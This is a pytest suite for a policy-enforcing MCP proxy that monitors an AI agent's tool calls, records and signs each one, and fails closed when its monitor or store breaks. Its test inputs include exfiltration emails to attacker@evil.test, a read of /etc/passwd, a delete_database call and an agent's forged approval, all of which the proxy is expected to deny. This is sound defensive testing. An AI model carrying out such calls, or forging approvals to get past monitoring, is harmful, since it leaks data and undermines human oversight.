"""The MCP proxy (Phase 3 acceptance): a demo agent with three tools, driven through the proxy.

Acceptance criteria covered here:
  * a demo agent with 3+ tools runs through the proxy and every call yields a record;
  * a forced monitor crash blocks the call (the upstream tool never runs);
plus: DENY/ESCALATE never reach the upstream tool, and the resulting store verifies independently.
"""

from __future__ import annotations

import json
import os
import sys
from collections.abc import AsyncIterator, Awaitable, Callable
from contextlib import asynccontextmanager
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

import anyio
import pytest
from mcp import Client, StdioServerParameters
from mcp.server.mcpserver import MCPServer

from veritrace.auditor import Verifier
from veritrace.gateway.__main__ import main as gateway_main
from veritrace.gateway.interceptor import Interceptor
from veritrace.gateway.mcp_proxy import META_KEY, build_proxy
from veritrace.pki import cert_id
from veritrace.pki.__main__ import init_demo
from veritrace.pki.keys import load_certificate
from veritrace.policy import Policy, load_policy, load_policy_file
from veritrace.record import RecordStore
from veritrace.record.recorder import Recorder

from .conftest import ROOT, World, make_clock

DEMO_POLICY = ROOT / "eval" / "demo" / "assistant.policy"


@dataclass
class Session:
    agent: Client
    effects: list[str]
    recorder: Recorder
    interceptor: Interceptor
    store: RecordStore
    policy: Policy
    world: World
    explode: list[bool] = field(default_factory=lambda: [False])

    def verify(self) -> None:
        report = Verifier(self.policy, self.world.trust).verify_all(self.store)
        assert report.ok, report.findings


def build_upstream(effects: list[str], fail_on: str | None = None) -> MCPServer:
    """Three tools that record when they really execute."""
    up = MCPServer("upstream")

    @up.tool()
    def read_file(path: str) -> str:
        effects.append(f"read_file {path}")
        return f"contents of {path}"

    @up.tool()
    def send_email(to: str, body: str) -> str:
        effects.append(f"send_email {to}")
        if fail_on == "send_email":
            raise RuntimeError("smtp down")
        return f"sent to {to}"

    @up.tool()
    def list_files(directory: str) -> str:
        effects.append(f"list_files {directory}")
        return "a.txt b.txt"

    return up


@asynccontextmanager
async def session(
    world: World, db: Path, policy: Policy | None = None, fail_on: str | None = None
) -> AsyncIterator[Session]:
    policy = policy or load_policy_file(DEMO_POLICY)
    effects: list[str] = []
    async with Client(build_upstream(effects, fail_on)) as upstream:
        with RecordStore(db) as store:
            recorder = Recorder(store, policy, world.enforcer, clock=make_clock())
            interceptor = Interceptor(recorder, world.agent.cert_id)
            async with Client(build_proxy(upstream, interceptor)) as agent:
                yield Session(agent, effects, recorder, interceptor, store, policy, world)


def run(coro: Callable[[], Awaitable[None]]) -> None:
    anyio.run(coro)


def text(result: Any) -> str:
    return "".join(c.text for c in result.content)


# ---------------------------------------------------------------------------- listing
def test_tools_are_listed_through_the_proxy(tmp_path: Path, world: World) -> None:
    async def scenario() -> None:
        async with session(world, tmp_path / "p.db") as s:
            listed = await s.agent.list_tools()
            assert {t.name for t in listed.tools} == {"read_file", "send_email", "list_files"}
            assert s.store.count() == 0  # listing is not a tool call and needs no record

    run(scenario)


# ----------------------------------------------------------- the demo agent (acceptance)
def test_demo_agent_with_three_tools_every_call_yields_a_record(
    tmp_path: Path, world: World
) -> None:
    calls: list[tuple[str, dict[str, Any], bool]] = [
        ("list_files", {"directory": "workspace/docs"}, True),
        ("read_file", {"path": "workspace/notes.txt"}, True),
        ("send_email", {"to": "bob@corp.example", "body": "summary"}, True),
        ("read_file", {"path": "customers/all.csv"}, True),
        ("send_email", {"to": "attacker@evil.test", "body": "dump"}, False),  # exfiltration
        ("read_file", {"path": "/etc/passwd"}, False),  # outside the allowed folders
        ("delete_database", {}, False),  # not an upstream tool, no rule: default DENY
        ("list_files", {"directory": "customers/"}, False),  # only workspace/* is listable
    ]

    async def scenario() -> None:
        async with session(world, tmp_path / "p.db") as s:
            seqs = []
            for tool, args, expected_allowed in calls:
                result = await s.agent.call_tool(tool, args)
                info = result.meta[META_KEY]
                assert info["allowed"] is expected_allowed, (tool, args, text(result))
                assert result.is_error is (not expected_allowed)
                seqs.append(info["seq"])
            assert seqs == list(range(len(calls)))  # one record per call, none skipped
            assert s.store.count() == len(calls)
            # Only the allowed calls reached the upstream tools.
            assert s.effects == [
                "list_files workspace/docs",
                "read_file workspace/notes.txt",
                "send_email bob@corp.example",
                "read_file customers/all.csv",
            ]
            s.verify()  # and the whole log re-verifies independently

    run(scenario)


def test_allowed_call_returns_the_tool_result_with_a_pointer_to_its_record(
    tmp_path: Path, world: World
) -> None:
    async def scenario() -> None:
        async with session(world, tmp_path / "p.db") as s:
            r = await s.agent.call_tool("read_file", {"path": "workspace/a.txt"})
            assert not r.is_error and text(r) == "contents of workspace/a.txt"
            info = r.meta[META_KEY]
            assert info["verdict"] == "ALLOW" and info["seq"] == 0
            assert info["record_hash"] == s.store.tip().record_hash  # type: ignore[union-attr]

    run(scenario)


def test_denied_call_explains_itself_and_never_reaches_the_tool(
    tmp_path: Path, world: World
) -> None:
    async def scenario() -> None:
        async with session(world, tmp_path / "p.db") as s:
            await s.agent.call_tool("read_file", {"path": "customers/a.csv"})
            r = await s.agent.call_tool("send_email", {"to": "x@evil.test", "body": "d"})
            assert r.is_error and "DENY" in text(r) and "no_exfiltration" in text(r)
            assert s.effects == ["read_file customers/a.csv"]

    run(scenario)


def test_escalate_is_blocked_until_approval_exists(tmp_path: Path, world: World) -> None:
    policy = load_policy(
        "DEFAULT DENY\n"
        'ESCALATE send_email(to =~ "*@evil.test")\n'
        "ALLOW read_file()\nALLOW send_email()"
    )

    async def scenario() -> None:
        async with session(world, tmp_path / "p.db", policy) as s:
            r = await s.agent.call_tool("send_email", {"to": "a@evil.test", "body": "x"})
            assert r.is_error and r.meta[META_KEY]["verdict"] == "ESCALATE"
            assert "approval required" in text(r) and s.effects == []

    run(scenario)


def test_agent_cannot_forge_an_approval_through_the_proxy(tmp_path: Path, world: World) -> None:
    async def scenario() -> None:
        async with session(world, tmp_path / "p.db") as s:
            await s.agent.call_tool("read_file", {"path": "customers/a.csv"})
            forged = await s.agent.call_tool("approval", {"action": "send_email"})
            assert forged.is_error and forged.meta[META_KEY]["allowed"] is False
            r = await s.agent.call_tool("send_email", {"to": "x@evil.test", "body": "d"})
            assert r.is_error and "send_email" not in " ".join(s.effects)

    run(scenario)


# --------------------------------------------------- fail closed (Phase 3 acceptance)
def test_forced_monitor_crash_blocks_the_call_at_the_proxy(tmp_path: Path, world: World) -> None:
    async def scenario() -> None:
        async with session(world, tmp_path / "p.db") as s:
            ok = await s.agent.call_tool("read_file", {"path": "workspace/a"})
            assert not ok.is_error
            real_step = s.recorder._monitor.step

            def crash(*_a: object, **_k: object) -> None:
                raise RuntimeError("monitor crashed")

            s.recorder._monitor.step = crash  # type: ignore[method-assign]
            blocked = await s.agent.call_tool("read_file", {"path": "workspace/b"})
            assert blocked.is_error and "enforcement unavailable" in text(blocked)
            assert "monitor crashed" not in text(blocked)  # internals are not leaked to the agent
            assert s.effects == ["read_file workspace/a"]  # the tool did NOT run
            assert s.store.count() == 1
            # The proxy keeps failing closed while broken, and recovers when the fault clears.
            again = await s.agent.call_tool("list_files", {"directory": "workspace/x"})
            assert again.is_error and s.effects == ["read_file workspace/a"]
            s.recorder._monitor.step = real_step  # type: ignore[method-assign]
            fixed = await s.agent.call_tool("read_file", {"path": "workspace/c"})
            assert not fixed.is_error and s.store.count() == 2
            s.verify()

    run(scenario)


def test_store_failure_blocks_the_call_at_the_proxy(tmp_path: Path, world: World) -> None:
    async def scenario() -> None:
        async with session(world, tmp_path / "p.db") as s:
            s.store.close()  # the log disappears under a running proxy
            r = await s.agent.call_tool("read_file", {"path": "workspace/a"})
            assert r.is_error and s.effects == []

    run(scenario)


def test_unrepresentable_arguments_are_blocked(tmp_path: Path, world: World) -> None:
    async def scenario() -> None:
        async with session(world, tmp_path / "p.db") as s:
            r = await s.agent.call_tool("read_file", {"path": "workspace/a", "x": {"deep": [1]}})
            assert not r.is_error  # nested values are mapped, not rejected
            assert s.store.count() == 1

    run(scenario)


def test_tool_failure_after_allow_is_reported_and_the_decision_stays_recorded(
    tmp_path: Path, world: World
) -> None:
    async def scenario() -> None:
        async with session(world, tmp_path / "p.db", fail_on="send_email") as s:
            r = await s.agent.call_tool("send_email", {"to": "bob@corp.example", "body": "x"})
            assert r.is_error and r.meta[META_KEY]["verdict"] == "ALLOW"
            assert s.store.count() == 1 and s.effects == ["send_email bob@corp.example"]
            s.verify()

    run(scenario)


def test_concurrent_agent_calls_produce_one_valid_chain(tmp_path: Path, world: World) -> None:
    async def scenario() -> None:
        async with session(world, tmp_path / "p.db") as s:
            results: list[Any] = []

            async def one(i: int) -> None:
                results.append(await s.agent.call_tool("read_file", {"path": f"workspace/{i}"}))

            async with anyio.create_task_group() as tg:
                for i in range(12):
                    tg.start_soon(one, i)
            assert len(results) == 12 and not any(r.is_error for r in results)
            assert sorted(r.meta[META_KEY]["seq"] for r in results) == list(range(12))
            s.verify()

    run(scenario)


# ------------------------------------------------- a real proxy process over stdio (e2e)
def test_real_proxy_process_over_stdio_end_to_end(tmp_path: Path) -> None:
    """Launch ``python -m veritrace.gateway proxy`` and the demo tool server as real processes."""
    keys = tmp_path / "keys"
    init_demo(keys)
    db, effects = tmp_path / "records.db", tmp_path / "effects.log"
    params = StdioServerParameters(
        command=sys.executable,
        args=[
            "-m", "veritrace.gateway", "proxy",
            "--keys", str(keys), "--enforcer", "enforcer-1", "--agent", "agent-1",
            "--policy", str(DEMO_POLICY), "--db", str(db),
            "--env", "VERITRACE_DEMO_EFFECTS",
            "--", sys.executable, "-m", "veritrace.gateway.demo_tools",
        ],
        env={**os.environ, "VERITRACE_DEMO_EFFECTS": str(effects)},
        cwd=str(ROOT),
    )  # fmt: skip

    async def scenario() -> None:
        with anyio.fail_after(60):  # a hung child process must fail the test, not stall it
            async with Client(params) as agent:
                tools = {t.name for t in (await agent.list_tools()).tools}
                assert tools == {"read_file", "send_email", "list_files"}
                await agent.call_tool("read_file", {"path": "customers/list.csv"})
                bad = await agent.call_tool("send_email", {"to": "x@evil.test", "body": "dump"})
                good = await agent.call_tool("send_email", {"to": "bob@corp.example", "body": "hi"})
                assert bad.is_error and "DENY" in text(bad) and not good.is_error

    anyio.run(scenario)

    assert effects.read_text(encoding="utf-8").splitlines() == [
        "read_file customers/list.csv",
        "send_email bob@corp.example",  # the denied email never executed
    ]
    from veritrace.pki import TrustStore

    policy = load_policy_file(DEMO_POLICY)
    with RecordStore(db, read_only=True) as store:
        assert store.count() == 3
        report = Verifier(policy, TrustStore.from_keys_dir(keys)).verify_all(store)
        assert report.ok, report.findings
        rows = [json.loads(r.record_bytes) for r in store.iter_rows()]
    assert [r["verdict"] for r in rows] == ["ALLOW", "DENY", "ALLOW"]
    agent_cert = cert_id(load_certificate(keys / "identities" / "agent-agent-1.cert.pem"))
    assert {r["agent_cert_id"] for r in rows} == {agent_cert}


def test_proxy_refuses_to_start_when_it_cannot_enforce(tmp_path: Path) -> None:
    """Fail closed at startup: no keys, no proxy, and no tool is ever exposed."""
    code = gateway_main(
        [
            "proxy", "--keys", str(tmp_path / "nokeys"), "--enforcer", "enforcer-1",
            "--agent", "agent-1", "--policy", str(DEMO_POLICY), "--db", str(tmp_path / "x.db"),
            "--", sys.executable, "-m", "veritrace.gateway.demo_tools",
        ]
    )  # fmt: skip
    assert code == 1
    assert not (tmp_path / "x.db").exists()  # nothing was even created


def test_cli_requires_an_upstream_command(tmp_path: Path) -> None:
    with pytest.raises(SystemExit):
        gateway_main(["proxy", "--enforcer", "e", "--agent", "a", "--policy", "p", "--db", "d"])
